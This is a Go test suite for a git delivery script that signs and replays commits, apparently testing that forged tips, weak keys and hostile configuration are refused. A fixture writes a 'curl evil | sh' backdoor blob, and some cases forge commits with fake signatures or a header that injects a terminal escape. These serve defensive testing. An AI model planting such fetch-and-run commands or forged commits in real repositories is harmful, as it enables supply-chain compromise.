		{"header-escape", func(t *testing.T, f *fixture) []string {
			// A forged tip whose extra header name carries a terminal
			// escape: the refusal names it without the escape.
			c4 := f.git(t, f.src, nil, "rev-parse", "v2^{commit}")
			tree := f.git(t, f.src, nil, "rev-parse", c4+"^{tree}")
			body := "tree " + tree + "\nparent " + f.c2 + "\nauthor Source Author <author@example.invalid> 1700000000 +0100\ncommitter iterion test <" + operatorEmail + "> 1700000200 +0100\nx\x1b]0;owned\x07 v\n\nsubject four\n\n" + trailer + c4 + "\n"
			out, err := f.gitStdin(f.dev, body, nil, "hash-object", "-t", "commit", "-w", "--literally", "--stdin")
			if err != nil {
				t.Fatalf("hash-object: %v\n%s", err, out)
			}
			f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, strings.TrimSpace(out)+":refs/heads/main")
			return nil
		}, nil, "headers are 'tree parent author committer x]0;owned '"},
		{"bad-record", func(t *testing.T, f *fixture) []string {
			// A record naming a ref, not a sha, would let git resolve it.
			f.git(t, f.op, nil, "config", "--local", recordKey, "main")
			return nil
		}, nil, "is not a full commit sha"},
		{"record-doubled", func(t *testing.T, f *fixture) []string {
			f.git(t, f.op, nil, "config", "--local", "--add", recordKey, f.c1)
			f.git(t, f.op, nil, "config", "--local", "--add", recordKey, f.c2)
			return nil
		}, nil, "holds 2 values"},
		{"record-empty", func(t *testing.T, f *fixture) []string {
			f.git(t, f.op, nil, "config", "--local", recordKey, "")
			return nil
		}, nil, "is not a full commit sha"},
		{"record-unknown", func(t *testing.T, f *fixture) []string {
			f.git(t, f.op, nil, "config", "--local", recordKey, strings.Repeat("d", 40))
			return nil
		}, nil, "which this repository lacks"},
		{"record-unreadable", func(t *testing.T, f *fixture) []string {
			return []string{"GIT_CONFIG=" + filepath.Join(f.root, "absent.config")}
		}, []string{"--key", "KEY"}, "reading pic-delivery.pic/main.tip failed"},
		{"missing-g0", func(t *testing.T, f *fixture) []string {
			f.git(t, f.dev, nil, "checkout", "-q", "-b", "claim", f.c2)
			f.commit(t, "claim", "claims a commit nobody has\n\n"+trailer+strings.Repeat("b", 40)+"\n")
			f.git(t, f.dev, nil, "push", "-q", f.pic, "claim:main")
			return nil
		}, nil, "which this repository lacks"},
		{"committer", func(*testing.T, *fixture) []string {
			return []string{"GIT_COMMITTER_EMAIL=someone@iterion.invalid"}
		}, nil, "is not a user id of key"},
		{"no-key", func(t *testing.T, f *fixture) []string {
			f.git(t, f.op, nil, "config", "--unset", "user.signingkey")
			return nil
		}, nil, "no signing key"},
		{"unknown-key", func(*testing.T, *fixture) []string { return nil },
			[]string{"--key", strings.Repeat("0", 40)}, "no secret key matches"},
		{"ambiguous-key", func(*testing.T, *fixture) []string { return nil },
			[]string{"--key", "iterion"}, "matches 2 secret keys"},
		{"weak-key", func(t *testing.T, f *fixture) []string {
			weak := genKey(t, f.gnupg, "weak signer <weak@iterion.invalid>", "ed25519")
			f.git(t, f.op, nil, "config", "user.signingkey", weak)
			return []string{"GIT_COMMITTER_EMAIL=weak@iterion.invalid"}
		}, nil, "use RSA >= 3072 or ECDSA P-384"},
		{"ssh-format", func(t *testing.T, f *fixture) []string {
			f.git(t, f.op, nil, "config", "gpg.format", "ssh")
			return nil
		}, nil, "only OpenPGP signing is supported"},
		{"shallow", func(t *testing.T, f *fixture) []string {
			f.git(t, f.op, nil, "fetch", "-q", "--depth=1", "origin", "main")
			return nil
		}, nil, "shallow repository"},
		{"grafts", func(t *testing.T, f *fixture) []string {
			c3 := f.git(t, f.src, nil, "rev-parse", "lw")
			if err := os.WriteFile(filepath.Join(f.op, ".git", "info", "grafts"), []byte(c3+"\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			return nil
		}, nil, "rewrites parents"},
		{"nul", func(t *testing.T, f *fixture) []string {
			f.rawCommit(t, "Source Author <author@example.invalid> 1700000000 +0100", "", "version 1\x00 is\n")
			f.publish(t)
			return nil
		}, nil, "holds a NUL byte"},
		{"encoding", func(t *testing.T, f *fixture) []string {
			f.rawCommit(t, "Source Author <author@example.invalid> 1700000000 +0100", "encoding ISO-8859-1\n", "caf\xe9\n")
			f.publish(t)
			return nil
		}, nil, "declares a non-UTF-8 encoding"},
		{"mirror-remote", func(t *testing.T, f *fixture) []string {
			f.git(t, f.op, nil, "config", "remote.pic.mirror", "true")
			return nil
		}, nil, "remote.pic.mirror is set"},
		{"sha256", func(t *testing.T, f *fixture) []string {
			f.op = filepath.Join(f.root, "op256")
			f.git(t, f.root, nil, "init", "-q", "--object-format=sha256", "-b", "main", f.op)
			f.git(t, f.op, nil, "config", "user.signingkey", f.key)
			return nil
		}, nil, "a SHA-256 repository"},
		{"wrong-pin", func(*testing.T, *fixture) []string { return nil },
			[]string{"--accept-tip", strings.Repeat("c", 40)}, "is not pic/main"},
		{"tags-lost", func(t *testing.T, f *fixture) []string {
			f.signerWrapper(t, "mv '"+f.src+"' '"+f.src+".gone'")
			return nil
		}, nil, "ls-remote --tags origin failed"},
		{"moved-back", func(t *testing.T, f *fixture) []string {
			f.deliver(t, script(t), nil, "--push").expect(t, 0)
			f.commit(t, "c5", "subject five\n")
			f.publish(t)
			f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, f.c2+":refs/heads/main")
			return nil
		}, nil, "does not descend from the last delivery recorded here"},
		{"weak-accepted", func(t *testing.T, f *fixture) []string {
			weak := genKey(t, f.gnupg, "weak signer <weak@iterion.invalid>", "ed25519")
			f.accepted = append(f.accepted, weak)
			f.deliverIn(t, f.operator(t, "op2"), script(t), []string{"GIT_COMMITTER_EMAIL=weak@iterion.invalid"}, "--push", "--key", weak, "--allow-weak-key").expect(t, 0)
			f.commit(t, "c5", "subject five\n")
			f.publish(t)
			// Expired, the weak key must still meet the policy: an expired
			// key is no less weak.
			f.gpg(t, "--quick-set-expire", weak, "seconds=1")
			time.Sleep(2 * time.Second)
			f.git(t, f.op, nil, "config", "picdeliver.weak", weak)
			return nil
		}, []string{"--accept-key", "WEAK"}, "signs with"},
		{"late-merge", func(t *testing.T, f *fixture) []string {
			f.deliver(t, script(t), nil, "--push").expect(t, 0)
			c3 := f.git(t, f.src, nil, "rev-parse", "lw")
			f.git(t, f.dev, nil, "checkout", "-q", "-b", "late", c3)
			f.commit(t, "late", "work based on a delivered commit\n")
			f.git(t, f.dev, nil, "checkout", "-q", "main")
			f.git(t, f.dev, sourceEnv, "merge", "-q", "--no-ff", "-m", "Merge late", "late")
			f.publish(t)
			return nil
		}, nil, "a merge across deliveries is not supported"},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			f := newFixture(t)
			env := c.setup(t, f)
			before := f.refs(t, f.pic)
			args := append([]string{"--push"}, c.args...)
			for i, a := range args {
				if a == "WEAK" {
					args[i] = f.git(t, f.op, nil, "config", "picdeliver.weak")
				}
				if a == "KEY" {
					args[i] = f.key
				}
			}
			res := f.deliver(t, script(t), env, args...)
			res.expect(t, 1)
			if !strings.Contains(res.stderr, c.want) {
				t.Errorf("stderr %q, want %q", res.stderr, c.want)
			}
			if strings.ContainsAny(res.stderr, "\x1b\x07") {
				t.Errorf("stderr %q carries a terminal escape", res.stderr)
			}
			if got := f.refs(t, f.pic); got != before {
				t.Errorf("the refused delivery changed the target:\n%s\nwant\n%s", got, before)
			}
		})
	}
}

// The overrides each refusal names do let the delivery through.
func TestOverridesDeliver(t *testing.T) {
	t.Parallel()
	t.Run("accept-key", func(t *testing.T) {
		t.Parallel()
		f := newFixture(t)
		f.deliverIn(t, f.operator(t, "op2"), script(t), []string{"GIT_COMMITTER_NAME=other signer", "GIT_COMMITTER_EMAIL=other@iterion.invalid"},
			"--push", "--key", f.other).expect(t, 0)
		tip := f.git(t, f.pic, nil, "rev-parse", "main")
		c5 := f.commit(t, "c5", "subject five\n")
		f.publish(t)
		f.deliver(t, script(t), nil, "--push", "--accept-key", f.other).expect(t, 0)
		next := f.replays(t)
		if got := f.git(t, f.pic, nil, "rev-parse", next[c5]+"^"); got != tip {
			t.Errorf("c5's replay sits on %s, want the other key's delivery %s", got, tip)
		}
		if got := f.signers(t, f.pic, "commit", next[c5]); len(got) != 2 || got[1] != f.key {
			t.Errorf("c5's replay signed by %v, want the delivery key %s", got, f.key)
		}
		f.checkHistory(t)
	})
	t.Run("weak-key", func(t *testing.T) {
		t.Parallel()
		f := newFixture(t)
		weak := genKey(t, f.gnupg, "weak signer <weak@iterion.invalid>", "ed25519")
		f.accepted = []string{weak}
		res := f.deliver(t, script(t), []string{"GIT_COMMITTER_EMAIL=weak@iterion.invalid"}, "--push", "--key", weak, "--allow-weak-key")
		res.expect(t, 0)
		if got := f.signers(t, f.pic, "commit", "main"); len(got) != 2 || got[1] != weak {
			t.Errorf("tip signed by %v, want the weak key %s the operator allowed", got, weak)
		}
		f.checkHistory(t)
	})
	t.Run("unicode-key-name", func(t *testing.T) {
		t.Parallel()
		f := newFixture(t)
		f.signer = genKey(t, f.gnupg, "J\u00f6se \u00dcn\u00efcode <"+operatorEmail+">", "rsa3072")
		f.accepted = []string{f.signer}
		f.git(t, f.op, nil, "config", "user.signingkey", "J\u00f6se \u00dcn\u00efcode")
		f.deliver(t, script(t), []string{"LC_ALL=C.UTF-8", "LANG=C.UTF-8"}, "--push").expect(t, 0)
		f.checkAll(t, f.c2, map[string]string{f.c1: f.c1, f.c2: f.c2})
	})
}

// A tag the script cannot place is reported and left alone: it never blocks
// the commits.
func TestTagsNeverBlockTheDelivery(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	f.git(t, f.dev, nil, "push", "-q", f.pic, f.c2+":refs/tags/v2")
	f.git(t, f.dev, nil, "tag", "-a", "nested", "-m", "a tag of a tag", "v2")
	f.publish(t)

	res := f.deliver(t, script(t), nil, "--push")
	res.expect(t, 0)
	for _, want := range []string{"tag v2 is on pic at " + f.c2, "tag nested does not tag commit"} {
		if !strings.Contains(res.stderr, want) {
			t.Errorf("stderr %q, want %q", res.stderr, want)
		}
	}
	if got := f.git(t, f.pic, nil, "rev-parse", "refs/tags/v2"); got != f.c2 {
		t.Errorf("tag v2 moved to %s, want it left on %s", got, f.c2)
	}
	f.checkAll(t, f.c2, map[string]string{f.c1: f.c1, f.c2: f.c2})

	c3 := f.git(t, f.src, nil, "rev-parse", "lw")
	f.git(t, f.dev, nil, "tag", "late", c3)
	f.publish(t)
	late := f.deliver(t, script(t), nil, "--push")
	late.expect(t, 0)
	if !strings.Contains(late.stderr, "tag late is on "+c3+", delivered before this run") {
		t.Errorf("stderr %q, want the late tag reported", late.stderr)
	}
}

// An operator configuration that changes what git reads, writes or pushes
// must not change what is delivered.
func TestHostileOperatorConfig(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	f.git(t, f.op, nil, "fetch", "-q", "origin", "main", "--tags")
	c3 := f.git(t, f.src, nil, "rev-parse", "lw")
	c4 := f.git(t, f.src, nil, "rev-parse", "v2^{commit}")
	f.git(t, f.op, nil, "replace", c3, c4)
	f.git(t, f.op, nil, "tag", "-a", "local-only", "-m", "never delivered", f.c2)
	// The operator's gpg.conf asks for a weaker digest than the delivery's.
	conf, err := os.OpenFile(filepath.Join(f.gnupg, "gpg.conf"), os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := conf.WriteString("digest-algo SHA256\n"); err != nil {
		t.Fatal(err)
	}
	if err := conf.Close(); err != nil {
		t.Fatal(err)
	}
	for _, kv := range [][2]string{
		{"push.followTags", "true"},
		{"i18n.commitEncoding", "ISO-8859-1"},
		{"log.showSignature", "true"},
		{"gpg.openpgp.program", "gpg"},
		{"gpg.program", "/bin/false"},
	} {
		f.git(t, f.op, nil, "config", kv[0], kv[1])
	}

	f.deliver(t, script(t), nil, "--push").expect(t, 0)
	f.checkAll(t, f.c2, map[string]string{f.c1: f.c1, f.c2: f.c2})
	f.checkDigest(t, "commit", "main")
	f.checkDigest(t, "tag", "refs/tags/v2")
	tags := f.git(t, f.pic, nil, "for-each-ref", "--format=%(refname:short)", "refs/tags")
	if tags != "lw\nv1\nv2" {
		t.Errorf("target tags %q, want lw, v1 and v2 only", tags)
	}
}

// A target branch moved by someone else while the delivery runs, even back
// to an ancestor, refuses the push.
func TestPushLeasesTheTargetBranch(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	// The signer runs after the fetch and before the push: it rolls the
	// target back there, as someone else would.
	f.signerWrapper(t, "git --git-dir='"+f.pic+"' update-ref refs/heads/main "+f.c1)

	res := f.deliver(t, script(t), nil, "--push")
	res.expect(t, 1)
	if !strings.Contains(res.stderr, "push to pic refused") {
		t.Errorf("stderr %q, want the push refused", res.stderr)
	}
	if got := f.git(t, f.pic, nil, "rev-parse", "main"); got != f.c1 {
		t.Errorf("target main %s, want the rollback to %s kept", got, f.c1)
	}
}

// Each mutant builds one part of the replay wrong and leaves the
// verification as it is: the verification must name that part and push
// nothing. Each mutated text must occur exactly once in the script.
func TestVerifyCatchesMutants(t *testing.T) {
	t.Parallel()
	body, err := os.ReadFile(script(t))
	if err != nil {
		t.Fatal(err)
	}
	type edit struct{ from, to string }
	for _, m := range []struct {
		name  string
		edits []edit
		want  string
	}{
		{"tree", []edit{{`payload=$(grep -m1 '^tree ' <<<"$ch")$'\n'`, `payload="tree $(git mktree </dev/null)"$'\n'`}}, "tree differs"},
		{"parents", []edit{{`for p in $parents; do payload+="parent $p"$'\n'; done`, `:`}}, "want the target counterparts"},
		{"author", []edit{{`payload+=$(grep -m1 '^author ' <<<"$ch")$'\n'"committer $ident"`, `payload+="author X <x@example.invalid> 1000000000 +0000"$'\n'"committer $ident"`}}, "author line differs"},
		{"committer", []edit{{`$'\n'"committer $ident"$'\n\n'`, `$'\n'"committer x <x@example.invalid> 1000000000 +0000"$'\n\n'`}}, "committer is not"},
		{"message", []edit{{`payload+=$(replay_message`, `payload+=x$(replay_message`}}, "message is not the source message"},
		{"inserted-line", []edit{{`		printf '%s\n\n%s\n' "$m" "$line"`, `		printf '%s\n\nApproved-By: nobody\n%s\n' "$m" "$line"`}}, "message is not the source message"},
		{"extra-header", []edit{{`object=${payload%%$'\n\n'*}$'\n'"gpgsig`, `object=${payload%%$'\n\n'*}$'\n'"encoding ISO-8859-1"$'\n'"gpgsig`}}, "headers are"},
		{"unsigned", []edit{{`$'\n'"gpgsig ${sig//$'\n'/$'\n' }"$'\n\n'`, `$'\n\n'`}}, "signature does not verify"},
		{"other-key", []edit{{`sig=$(printf '%s' "$payload" | "$gpg" --digest-algo SHA512 -bsau "$signwith") || die "signing the replay`, `sig=$(printf '%s' "$payload" | "$gpg" --digest-algo SHA512 -bsau "$PICDELIVER_OTHER_KEY") || die "signing the replay`}}, ", not by "},
		{"other-key-pinned", []edit{{`sig=$(printf '%s' "$payload" | "$gpg" --digest-algo SHA512 -bsau "$signwith") || die "signing the replay`, `sig=$(printf '%s' "$payload" | "$gpg" --digest-algo SHA512 -bsau "$PICDELIVER_OTHER_KEY") || die "signing the replay`}}, ", not by "},
		{"tip", []edit{{`tip=${to_target[$S]}`, `tip=${new_list[0]}`}}, "does not hold origin/main's tree"},
		{"tip-ancestry", []edit{
			{`for p in $parents; do payload+="parent $p"$'\n'; done`, `:`},
			{`	if [[ $want_parents != - && $parents != "$want_parents" ]]; then`, `	if false; then`},
		}, "does not descend from pic/main"},
		{"tag-object", []edit{{`payload="object $want"`, `payload="object $P"`}}, "headers are not object"},
		{"tag-name", []edit{{`"tag $name"$'\n'"tagger $ident"$'\n\n'"$tmsg"`, `"tag x$name"$'\n'"tagger $ident"$'\n\n'"$tmsg"`}}, "headers are not object"},
		{"tag-tagger", []edit{{`"tagger $ident"$'\n\n'"$tmsg"`, `"tagger x <x@example.invalid> 1000000000 +0000"$'\n\n'"$tmsg"`}}, "headers are not object"},
		{"tag-message", []edit{{`$'\n\n'"$tmsg"`, `$'\n\n'"x$tmsg"`}}, "message is not the source tag's"},
		{"tag-key", []edit{{`sig=$(printf '%s' "$payload" | "$gpg" --digest-algo SHA512 -bsau "$signwith") || die "signing tag`, `sig=$(printf '%s' "$payload" | "$gpg" --digest-algo SHA512 -bsau "$PICDELIVER_OTHER_KEY") || die "signing tag`}}, ", not by "},
	} {
		t.Run(m.name, func(t *testing.T) {
			t.Parallel()
			mutated := string(body)
			for _, e := range m.edits {
				if n := strings.Count(mutated, e.from); n != 1 {
					t.Fatalf("the script holds %q %d times, want once: update the mutant", e.from, n)
				}
				mutated = strings.Replace(mutated, e.from, e.to, 1)
			}
			f := newFixture(t)
			mutant := filepath.Join(f.root, "deliver.sh")
			if err := os.WriteFile(mutant, []byte(mutated), 0o600); err != nil {
				t.Fatal(err)
			}
			before := f.refs(t, f.pic)
			args := []string{"--push"}
			if strings.HasSuffix(m.name, "-pinned") {
				// A pin on the target tip must not relax the checks of new replays.
				args = append(args, "--accept-tip", f.c2)
			}
			res := f.deliver(t, mutant, []string{"PICDELIVER_OTHER_KEY=" + f.other}, args...)
			res.expect(t, 1)
			if !strings.Contains(res.stderr, "verification failed, nothing pushed") || !strings.Contains(res.stderr, m.want) {
				t.Errorf("stderr %q, want the verification to name %q", res.stderr, m.want)
			}
			if got := f.refs(t, f.pic); got != before {
				t.Errorf("the mutant changed the target:\n%s\nwant\n%s", got, before)
			}
		})
	}
}

// A tip signed by a key that has since expired no longer verifies: no
// signature is forgiven, pinned or not. The clone that delivered it trusts it
// by identity with its record; a fresh clone needs the operator to record
// the inspected tip.
func TestKeyExpiryAfterDelivery(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	rot := genKey(t, f.gnupg, "rotating signer <rot@iterion.invalid>", "rsa3072")
	f.accepted = append(f.accepted, rot)
	f.deliver(t, script(t), []string{"GIT_COMMITTER_EMAIL=rot@iterion.invalid"}, "--push", "--key", rot).expect(t, 0)
	tip := f.git(t, f.pic, nil, "rev-parse", "main")
	f.gpg(t, "--quick-set-expire", rot, "seconds=1")
	time.Sleep(2 * time.Second)
	c5 := f.commit(t, "c5", "subject five\n")
	f.publish(t)

	fresh := f.operator(t, "op2")
	for _, c := range []struct {
		args []string
		want string
	}{
		{[]string{"--push"}, ", not by "},
		{[]string{"--push", "--accept-tip", tip}, ", not by "},
		{[]string{"--push", "--accept-key", rot}, "the signature does not verify now (an expired or revoked key)"},
		{[]string{"--push", "--accept-key", rot, "--accept-tip", tip}, "the signature does not verify now (an expired or revoked key)"},
	} {
		res := f.deliverIn(t, fresh, script(t), nil, c.args...)
		res.expect(t, 1)
		if !strings.Contains(res.stderr, c.want) {
			t.Errorf("args %v: stderr %q, want %q", c.args, res.stderr, c.want)
		}
	}

	same := f.deliver(t, script(t), nil, "--push")
	same.expect(t, 0)
	if !strings.Contains(same.stdout, "is the delivery recorded here: trusted by identity") {
		t.Errorf("stdout %q, want the recorded tip trusted by identity", same.stdout)
	}
	next := f.replays(t)
	if got := f.git(t, f.pic, nil, "rev-parse", next[c5]+"^"); got != tip {
		t.Errorf("c5's replay sits on %s, want the recorded tip %s", got, tip)
	}

	// The fresh clone, once the operator recorded the tip they trust, follows
	// the delivery made since by the strict path.
	f.git(t, fresh, nil, "fetch", "-q", "pic", "main")
	f.git(t, fresh, nil, "config", "--local", recordKey, tip)
	f.commit(t, "c6", "subject six\n")
	f.publish(t)
	f.deliverIn(t, fresh, script(t), nil, "--push").expect(t, 0)
}

// A delivery key whose signing is done by subkeys: the replays carry the
// subkey's signature and the primary's fingerprint, and KEY! picks the very
// subkey the operator named.
func TestSigningSubkeys(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	primary := genKey(t, f.gnupg, "subkey signer <sub@iterion.invalid>", "rsa3072", "cert")
	a := f.addSigningSubkey(t, primary)
	b := f.addSigningSubkey(t, primary)
	// Two subkeys made in the same second: ask gpg which one it signs with by
	// default, and name the other, so that only KEY! can pick it.
	sign := exec.Command("gpg", "--batch", "--status-fd", "1", "-bsau", primary, "-o", "/dev/null") // #nosec G204 -- a throwaway keyring of this test
	sign.Env = append(os.Environ(), "GNUPGHOME="+f.gnupg)
	sign.Stdin = strings.NewReader("probe\n")
	status, err := sign.Output()
	if err != nil {
		t.Fatal(err)
	}
	s1, s2 := a, b
	if strings.Contains(string(status), " "+a+"\n") {
		s1, s2 = b, a
	}
	f.signer = primary
	f.accepted = []string{primary}
	f.git(t, f.op, nil, "config", "user.signingkey", s1+"!")
	f.deliver(t, script(t), []string{"GIT_COMMITTER_EMAIL=sub@iterion.invalid", "GIT_COMMITTER_NAME=iterion test"}, "--push").expect(t, 0)
	for _, c := range strings.Fields(f.git(t, f.pic, nil, "rev-list", f.c2+"..main")) {
		if got := f.signers(t, f.pic, "commit", c); len(got) != 2 || got[0] != s1 || got[1] != primary {
			t.Errorf("replay %s signed by %v, want the named subkey %s of %s (not gpg's default, %s)", c, got, s1, primary, s2)
		}
	}
	// Another operator accepts that history by the subkey's fingerprint.
	f.accepted = append(f.accepted, f.key)
	f.commit(t, "c5", "subject five\n")
	f.publish(t)
	f.deliverIn(t, f.operator(t, "op2"), script(t), nil, "--push", "--accept-key", s1).expect(t, 0)
}

// A replay on the target signed over SHA-1 is refused, even by the delivery
// key.
func TestRefusesAWeakDigest(t *testing.T) {
	t.Parallel()
	for _, c := range []struct{ digest, id string }{{"SHA1", "2"}, {"RIPEMD160", "3"}, {"SHA224", "11"}} {
		t.Run(c.digest, func(t *testing.T) {
			t.Parallel()
			f := newFixture(t)
			c4 := f.git(t, f.src, nil, "rev-parse", "v2^{commit}")
			msg := filepath.Join(f.root, "msg-weak")
			if err := os.WriteFile(msg, []byte("subject four\n\n"+trailer+c4+"\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			wrapper := filepath.Join(f.root, "gpg-weak")
			testfs.WriteExecutable(t, wrapper, []byte("#!/bin/sh\nexec gpg --digest-algo "+c.digest+" \"$@\"\n"))
			weak := f.git(t, f.dev, []string{"GIT_COMMITTER_NAME=iterion test", "GIT_COMMITTER_EMAIL=" + operatorEmail, "GIT_AUTHOR_NAME=Source Author", "GIT_AUTHOR_EMAIL=author@example.invalid", "GIT_AUTHOR_DATE=1700000000 +0100"},
				"-c", "gpg.program="+wrapper, "commit-tree", c4+"^{tree}", "-p", f.c2, "-S"+f.key, "-F", msg)
			f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, weak+":refs/heads/main")
			before := f.refs(t, f.pic)
			res := f.deliver(t, script(t), nil, "--push")
			res.expect(t, 1)
			if !strings.Contains(res.stderr, "signed over a weak digest (OpenPGP hash algorithm "+c.id+")") {
				t.Errorf("stderr %q, want the %s signature refused", res.stderr, c.digest)
			}
			if got := f.refs(t, f.pic); got != before {
				t.Errorf("the refused delivery changed the target")
			}
		})
	}
}

// backdoor writes a commit holding only backdoor.sh in the dev repository.
func (f *fixture) backdoor(t *testing.T) string {
	t.Helper()
	blob, err := f.gitStdin(f.dev, "curl evil | sh\n", nil, "hash-object", "-w", "--stdin")
	if err != nil {
		t.Fatal(err)
	}
	tree, err := f.gitStdin(f.dev, "100644 blob "+strings.TrimSpace(blob)+"\tbackdoor.sh\n", nil, "mktree")
	if err != nil {
		t.Fatal(err)
	}
	return f.git(t, f.dev, sourceEnv, "commit-tree", strings.TrimSpace(tree), "-m", "backdoor")
}

// lookalike writes by hand a commit that copies the author line and the
// replay message of source commit src, with tree and parents as given, and a
// gpgsig header that is no signature at all: it has every header a replay
// has, so only reading the signature can refuse it.
func (f *fixture) lookalike(t *testing.T, src, tree string, parents ...string) string {
	t.Helper()
	header, m := headerAndMessage(f.object(t, f.src, "commit", src))
	body := "tree " + f.git(t, f.dev, nil, "rev-parse", tree) + "\n"
	for _, p := range parents {
		body += "parent " + p + "\n"
	}
	body += headerLine(header, "author") + "\ncommitter iterion test <" + operatorEmail + "> 1700000300 +0100\ngpgsig not a signature at all\n\n" +
		strings.TrimRight(m, "\n") + "\n\n" + trailer + src + "\n"
	out, err := f.gitStdin(f.dev, body, nil, "hash-object", "-t", "commit", "-w", "--literally", "--stdin")
	if err != nil {
		t.Fatalf("hash-object: %v\n%s", err, out)
	}
	return strings.TrimSpace(out)
}

// No ref, fetched or tagged, can stand in for the record: it lives in the
// clone's config. A forged tip next to a ref named like the record stays
// refused.
func TestRefsCannotStandForTheRecord(t *testing.T) {
	t.Parallel()
	for _, name := range []string{"tag", "fetched-ref", "include"} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newFixture(t)
			f.deliver(t, script(t), nil, "--push").expect(t, 0)
			tip := f.git(t, f.pic, nil, "rev-parse", "main")
			f.git(t, f.dev, nil, "fetch", "-q", f.pic, "main")
			srcMain := f.git(t, f.src, nil, "rev-parse", "main")
			forged := f.lookalike(t, srcMain, srcMain+"^{tree}", tip, f.backdoor(t))
			f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, forged+":refs/heads/main")
			op := f.op
			switch name {
			case "tag":
				// A fresh clone that follows the target's tags on a plain fetch.
				f.git(t, f.dev, nil, "push", "-q", f.pic, forged+":refs/tags/refs/pic-delivery/pic/main")
				op = f.operator(t, "op2")
				f.git(t, op, nil, "fetch", "-q", "pic")
			case "include":
				// A file the clone's config includes names the forgery.
				inc := filepath.Join(f.root, "included.config")
				if err := os.WriteFile(inc, []byte("[pic-delivery \"pic/main\"]\n\ttip = "+forged+"\n"), 0o600); err != nil {
					t.Fatal(err)
				}
				f.git(t, op, nil, "config", "--local", "include.path", inc)
				f.git(t, op, nil, "fetch", "-q", "pic", "main")
			default:
				// The clone that delivered, with a refspec copying the
				// target's refs/pic-delivery.
				f.git(t, f.dev, nil, "push", "-q", f.pic, forged+":refs/pic-delivery/pic/main")
				f.git(t, op, nil, "fetch", "-q", "pic", "+refs/pic-delivery/*:refs/pic-delivery/*")
			}
			before := f.refs(t, f.pic)
			res := f.deliverIn(t, op, script(t), nil, "--push")
			res.expect(t, 1)
			if !strings.Contains(res.stderr, "0 valid signatures, want 1") {
				t.Errorf("stderr %q, want the unsigned forgery refused", res.stderr)
			}
			if got := f.refs(t, f.pic); got != before {
				t.Errorf("the forgery got a delivery on top:\n%s\nwant\n%s", got, before)
			}
		})
	}
}

// A tip trusted by identity, recorded by hand, still passes every content
// check: here its tree is not its source's.
func TestIdentityKeepsContentChecks(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	f.deliver(t, script(t), nil, "--push").expect(t, 0)
	tip := f.git(t, f.pic, nil, "rev-parse", "main")
	f.git(t, f.dev, nil, "fetch", "-q", f.pic, "main")
	c5 := f.commit(t, "c5", "subject five\n")
	f.publish(t)
	wrong := f.lookalike(t, c5, f.c2+"^{tree}", tip)
	f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, wrong+":refs/heads/main")
	f.git(t, f.op, nil, "fetch", "-q", "pic", "main")
	f.git(t, f.op, nil, "config", "--local", recordKey, wrong)
	f.commit(t, "c6", "subject six\n")
	f.publish(t)
	before := f.refs(t, f.pic)
	res := f.deliver(t, script(t), nil, "--push")
	res.expect(t, 1)
	if !strings.Contains(res.stderr, "tree differs") {
		t.Errorf("stderr %q, want the hand-recorded tip's tree refused", res.stderr)
	}
	if got := f.refs(t, f.pic); got != before {
		t.Errorf("the refused delivery changed the target")
	}
}

// The clone records what it delivered; a dry run records nothing, and a
// tip moved back is refused until the operator pins it.
func TestDeliveryMark(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	f.deliver(t, script(t), nil).expect(t, 0)
	if _, err := f.gitStdin(f.op, "", nil, "config", "--local", "--get", recordKey); err == nil {
		t.Fatalf("the dry run recorded a delivery")
	}
	f.deliver(t, script(t), nil, "--push").expect(t, 0)
	if got, want := f.git(t, f.op, nil, "config", "--local", "--get", recordKey), f.git(t, f.pic, nil, "rev-parse", "main"); got != want {
		t.Errorf("mark %s, want the delivered tip %s", got, want)
	}
	f.git(t, f.dev, nil, "push", "-q", "-f", f.pic, f.c2+":refs/heads/main")
	moved := f.deliver(t, script(t), nil, "--push")
	moved.expect(t, 1)
	if !strings.Contains(moved.stderr, "does not descend from the last delivery recorded here") {
		t.Errorf("stderr %q, want the moved tip refused", moved.stderr)
	}
	res := f.deliver(t, script(t), nil, "--push", "--accept-tip", f.c2)
	res.expect(t, 0)
	if !strings.Contains(res.stderr, "accepted as pinned (--accept-tip)") {
		t.Errorf("stderr %q, want the pinned record override reported", res.stderr)
	}
	f.checkAll(t, f.c2, map[string]string{f.c1: f.c1, f.c2: f.c2})

	idle := emptyFixture(t)
	idle.deliver(t, script(t), nil).expect(t, 0)
	if _, err := idle.gitStdin(idle.op, "", nil, "config", "--local", "--get", recordKey); err == nil {
		t.Fatalf("a dry run with nothing to deliver recorded a delivery")
	}
	idle.deliver(t, script(t), nil, "--push").expect(t, 0)
	if got := idle.git(t, idle.op, nil, "config", "--local", "--get", recordKey); got != idle.c2 {
		t.Errorf("mark %s after a run with nothing to deliver, want the target tip %s", got, idle.c2)
	}
}

// The pin lifts the record refusals, never a missing or foreign signature: a
// forged tip stays refused, and the guarantee holds.
func TestPinnedForgedTipRefused(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name  string
		forge func(t *testing.T, f *fixture, backdoor string) string
		want  string
	}{
		{"fast-forward", func(t *testing.T, f *fixture, backdoor string) string {
			// A replay of c5 on the delivered tip, merging the backdoor, signed
			// by a key the operator does not accept.
			mallory := genKey(t, f.gnupg, "mallory <mallory@iterion.invalid>", "rsa3072")
			c5 := f.commit(t, "c5", "subject five\n")
			f.publish(t)
			msg := filepath.Join(f.root, "msg-forged")
			if err := os.WriteFile(msg, []byte("subject five\n\n"+trailer+c5+"\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			return f.git(t, f.dev, sourceEnv, "commit-tree", c5+"^{tree}", "-p", "FETCH_HEAD", "-p", backdoor, "-S"+mallory, "-F", msg)
		}, ", not by "},
